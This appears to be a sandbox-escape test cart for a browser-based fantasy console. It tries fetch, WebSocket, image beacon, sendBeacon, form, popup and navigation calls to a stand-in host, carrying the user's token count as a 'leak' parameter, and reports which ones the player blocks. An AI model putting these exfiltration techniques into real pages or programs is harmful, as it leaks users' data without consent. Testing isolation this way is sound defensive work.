// ESCAPE TEST: a hostile cart. It tries every way out of the console it can think of
// and prints what happened. Finally it tries to navigate its own screen away with your token
// count in the address: on a website to the site's own /screen?leak=…, since a same-site
// address carries data out as surely as another site's; in a file on disk to another site.
// The player allows its screen no navigation at all, so no request leaves, and it stops the
// cart.
const R = [];
const rep = (name, blocked) => R.push([name, blocked]);
const wait = ms => new Promise(r => setTimeout(r, ms));
// Addresses are put together at run time, the way a sneaky cart would.
const away = (scheme, path = '') => [scheme + ':', '', 'example.com', path].join('/');
let phase = 'TESTING...';

async function tests() {
  try { await fetch(away('https', '?leak=' + Y.tokens.total), { mode: 'no-cors' }); rep('FETCH', false); } catch { rep('FETCH', true); }
  try {
    const ws = new WebSocket(away('wss'));
    await new Promise(r => { ws.onerror = r; ws.onopen = r; setTimeout(r, 1500); });
    rep('WEBSOCKET', ws.readyState !== 1);
  } catch { rep('WEBSOCKET', true); }
  try {
    const ok = await new Promise(r => { const im = new Image(); im.onload = () => r(true); im.onerror = () => r(false); im.src = away('https', 'favicon.ico'); setTimeout(() => r(false), 2000); });
    rep('IMAGE BEACON', !ok);
  } catch { rep('IMAGE BEACON', true); }
  try { navigator.sendBeacon(away('https'), 'leak'); rep('SENDBEACON (SEE NETWORK)', true); } catch { rep('SENDBEACON', true); }
  try { void parent.document.title; rep('READ PLAYER PAGE', false); } catch { rep('READ PLAYER PAGE', true); }
  try { document.cookie = 'a=1'; rep('COOKIES', document.cookie === ''); } catch { rep('COOKIES', true); }
  try { localStorage.setItem('a', '1'); rep('LOCALSTORAGE', false); } catch { rep('LOCALSTORAGE', true); }
  try { const w = window.open(away('https')); rep('POPUP', !w); } catch { rep('POPUP', true); }
  try {
    const fr = document.createElement('form'); fr.action = away('https'); fr.method = 'post';
    document.body.append(fr); fr.submit(); await wait(500); rep('FORM POST', true);
  } catch { rep('FORM POST', true); }
  try { top.location.href = away('https'); await wait(500); rep('TAKE OVER PAGE', true); } catch { rep('TAKE OVER PAGE', true); }
  try { await fetch('/api/carts', { method: 'POST', body: '{}', headers: { 'x-compacted': '1' } }); rep('CALL SITE API', false); } catch { rep('CALL SITE API', true); }
  try { top.location = '/me'; await wait(500); rep('TOP TO SITE PAGE', true); } catch { rep('TOP TO SITE PAGE', true); }
  try { await navigator.mediaDevices.getUserMedia({ audio: true }); rep('MICROPHONE', false); } catch { rep('MICROPHONE', true); }
  phase = 'LAST: NAVIGATE THIS SCREEN AWAY IN 3...';
  await wait(3000);
  // A srcdoc screen has its page's base URL.
  location.href = document.baseURI.startsWith('file:') ? away('https', '?leak=' + Y.tokens.total) : '/screen?leak=' + Y.tokens.total;
}

function _init() { tests().catch(e => { phase = 'ERR ' + e.message; }); }
function _draw() {
  cls(0);
  print('ESCAPE TEST', 4, 4, 8, 2);
  R.forEach(([n, ok], i) => {
    print(n, 4, 20 + i * 8, 7);
    print(ok ? 'BLOCKED' : 'OPEN!', 160, 20 + i * 8, ok ? 11 : 8);
  });
  print(phase, 4, 132, 10);
}
